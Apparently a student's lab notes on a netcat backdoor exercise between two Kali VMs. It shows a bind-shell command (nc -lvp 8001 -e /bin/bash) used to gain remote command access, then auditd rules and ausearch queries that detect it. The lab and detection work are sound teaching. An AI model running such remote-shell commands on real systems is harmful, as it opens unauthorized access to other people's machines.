
The backdoor lab is a way of showing what you can do with a backdoor on a system

#Commands & Syntax
nc -lvp 8001
What it does: Starts a netcat listener (-l) on port 8001 in verbose mode (-v)

nc -lvp 8001 -e /bin/bash
What it does: Starts a listener and pipes bash shell input/output over the connection - giving the connecting party a remote shell on this machine

nc X.X.X.X 8001
What it does: Connects to a netcat listener at the specified IP address on port 8001

sudo apt install auditd audispd-plugins
What it does: Installs the Linux audit daemon and plugins

sudo systemctl enable auditd
sudo systemctl start auditd
sudo systemctl status auditd
What it does: Enables auditd to start on boot, starts the service, and checks its running status

sudo ausearch -m USER_LOGIN -ts recent
What it does: Searches audit logs for USER_LOGIN events from the last 10 minutes

sudo ausearch -k bash-from-nc -i | grep 8001
What it does: Searches audit logs for events tagged with the bash-from-nc key, converts output to human-readable format, and filters for port 8001

sudo ausearch -k socket-bind | grep 8001
What it does: Searches audit logs for bind syscall events and filters for port 8001

sudo ausearch -k socket-connect -i | grep 8001
What it does: Searches audit logs for connect syscall events and filters for port 8001

Lab Work
Lab Name: Backdoor Lab - Netcat & APT Persistence
What we did:
Part 1 & 2: Preparation and Installing auditd

Logged into Kali Linux VM
Changed hostname to kali01-Drew
Verified apt update worked (ran keyring fix if needed)
Installed auditd and audispd-plugins
Enabled and started auditd service
Logged out and back in to generate login events
Verified logs were being written with ausearch
Part 3: Setting Up Audit Rules

Ran which bash to find bash path (/usr/bin/bash)
Created persistent rules file: /etc/audit/rules.d/netcat-lab.rules
Added three audit rules to the file:
Rule 1: Log all executions of /usr/bin/bash
Rule 2: Log all bind() system calls
Rule 3: Log all connect() system calls
Restarted auditd to apply rules
Part 4: IM on the DL (Netcat Chat)

Bob started listener: nc -lvp 8001
Eve connected: nc [Bob's IP] 8001
Eve typed message confirming connection
Bob received message on screen
Demonstrated raw TCP communication between two hosts
Part 5: Remote Shell (nc -e /bin/bash)

Bob broke previous session (Ctrl+C)
Bob restarted listener with bash: nc -lvp 8001 -e /bin/bash
Eve connected to Bob's machine
Eve ran hostname - saw Bob's computer name returned
Eve ran ifconfig - saw Bob's IP address and network configuration
Eve created and wrote to a file:
touch FakeEvidenceHere.txt
echo "password is 1337" > FakeEvidenceHere.txt
Bob opened new terminal and ran cat FakeEvidenceHere.txt - confirmed file exists with content
Switched roles and repeated entire process
Part 6: Log Analysis

Ran ausearch for bash executions: sudo ausearch -k bash-from-nc -i | grep 8001
Ran ausearch for bind events: sudo ausearch -k socket-bind | grep 8001
Ran ausearch for connect events: sudo ausearch -k socket-connect -i | grep 8001
Analyzed log output to see what auditd captured
Audit Rules File Contents:
-a always,exit -F arch=b64 -S execve -F path=/usr/bin/bash -k bash-from-nc
-a always,exit -F arch=b64 -S bind -k socket-bind
-a always,exit -F arch=b64 -S connect -k socket-connect
Results/observations:
Netcat Chat (Part 3):

Successfully established plain TCP communication between two VMs
No encryption - messages sent and received in plain text
Demonstrates how easy it is to establish covert communication channels
No authentication required to connect
Remote Shell (Part 4):

nc -lvp 8001 -e /bin/bash gave Eve full command-line access to Bob's machine
Eve could run any command as if sitting at Bob's keyboard
hostname returned Bob's machine name - confirming Eve was on Bob's system
ifconfig returned Bob's network configuration - not Eve's
FakeEvidenceHere.txt was created and stored on Bob's filesystem
Bob could see and read the file from his own machine
Log Analysis Results:

auditd successfully captured bash executions tied to port 8001
Bind rule logged when Bob's machine opened the listening port
Connect rule logged when Eve's machine connected
Logs captured timestamp, user, process ID, parent process, and command
Backdoor lab work
Deliverable 1:
{154B6FAA-D8AF-44EE-B9EF-11B8AD0C72FB}
Deliverable 2: Eve:
{F336FA67-6098-499B-949D-247000C961E4} Bob: I can't paste the screenshot here but drew z will have it
Deliverable 3: Eve:
{5507F26C-FF7C-4871-83A0-7A89D7466BEB}
Deliverable 4: Eve:
{31FE7A80-0C2C-4141-9063-3D9860E941E1}
Deliverable 5: Eve:
{3EC79DBC-42C1-4A36-9564-4C86EC9BDCFB}
Did not have time to switch roles. We understood both sides.
Deliverable 10:
Deliverable 11: Deliverable 11: Answer the following questions based on your experience in this lab: Explain, in your own words, how the nc -lvp 8001 listener and nc X.X.X.X 8001 client produced an interactive shell. Which side is executing the shell process in each variant? What is the difference in behavior between nc -lvp 8001 and nc -lvp 8001 -e /bin/bash? Why does the -e option change the attacker's capabilities? Why does sending plain text (e.g., echo “password is 1337” > FakeEvidenceHere.txt) demonstrate persistence of command execution, and where is that file stored? How might an attacker escalate from this simple shell to long-term control? List at least three techniques (e.g., persistence mechanisms, privilege escalation, scheduling tasks). Examine the ausearch output from your bash-from-nc rule. What specific information does the audit log capture about the bash execution? Identify at least 4 key fields (e.g., timestamp, user, process ID, parent process) and explain why each would be valuable to a security analyst. Your audit rule captured the bash execution on port 8001. If an attacker used port 443 instead (HTTPS), would your current rules still detect the activity? Why or why not? How might you modify your audit rules to be more flexible?
Notes & Questions
Netcat is a powerful dual-use tool - legitimate for testing, dangerous in the wrong hands
The -e flag is often disabled in modern "safe" versions of netcat (ncat) for security reasons
Always run auditd on production systems to maintain security visibility
Audit rules created with auditctl are not persistent - always save rules to /etc/audit/rules.d/
Port 443 (HTTPS) is commonly used by attackers to blend in with normal web traffic
Understanding attacker techniques is essential for building effective defenses
The cat command stands for concatenate - it reads and outputs file contents
Netcat derives its name from the cat command since it "cats" data across networks